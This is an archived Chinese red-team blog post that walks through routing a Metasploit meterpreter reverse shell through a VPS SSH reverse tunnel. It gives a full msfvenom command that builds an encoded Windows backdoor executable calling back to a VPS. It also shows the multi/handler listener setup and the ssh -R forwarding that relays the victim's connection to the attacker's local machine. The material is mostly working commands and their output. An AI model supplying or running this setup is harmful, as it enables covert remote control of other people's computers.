---
title: 通过VPS SSH隧道使用本地msf
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Port_Forward_using_VPS_SSH_Tunnel.html
published_at: '2016-03-11'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- tunnel
summary: 这里首先需要配置VPS ssh服务编辑 /etc/ssh/sshd_config在文件最后添加： GatewayPorts yes 重启ssh服务之后配置msf客户端:1msfvenom -p windows/meterpreter/reverse_tcp
  -e x86/shikata_ga_nai -i 5 -b ‘...
license: 版权归原作者所有
content_hash: sha256:55eb9c1ad5a768b4bd77854a7648edab7ce64306af9659d4ec8fdd148d20e3e7
---

> **原文标题**：通过VPS SSH隧道使用本地msf
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Port_Forward_using_VPS_SSH_Tunnel.html>
> **发布日期**：2016-03-11 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这里首先需要配置VPS ssh服务
编辑 /etc/ssh/sshd_config
在文件最后添加：

```
GatewayPorts yes
```

重启ssh服务
之后配置msf客户端:

```stylus
msfvenom -p windows/meterpreter/reverse_tcp -e x86/shikata_ga_nai -i 5 -b ‘\x00’ LHOST=[vpsIP] LPORT=8888 -f exe > abc.exe
```

之后本地启用监听：

```gams
msf > use exploit/multi/handler
msf exploit(handler) > set payload windows/meterpreter/reverse_tcp
payload => windows/meterpreter/reverse_tcp
msf exploit(handler) > set lhost 192.168.2.100
lhost => 192.168.2.100
msf exploit(handler) > set lport 8888
lport => 8888
msf exploit(handler) > set exitonsession false
exitonsession => false
msf exploit(handler) > exploit -j
[*] Exploit running as background job.

[*] Started reverse TCP handler on 192.168.2.100:8888
```

开启ssh隧道：

```css
ssh -N -R 8888:192.168.2.100:8888 echo@evi1cg.me
```

客户端被执行以后，成功返回回话：

![121221.png](./images/01.webp)
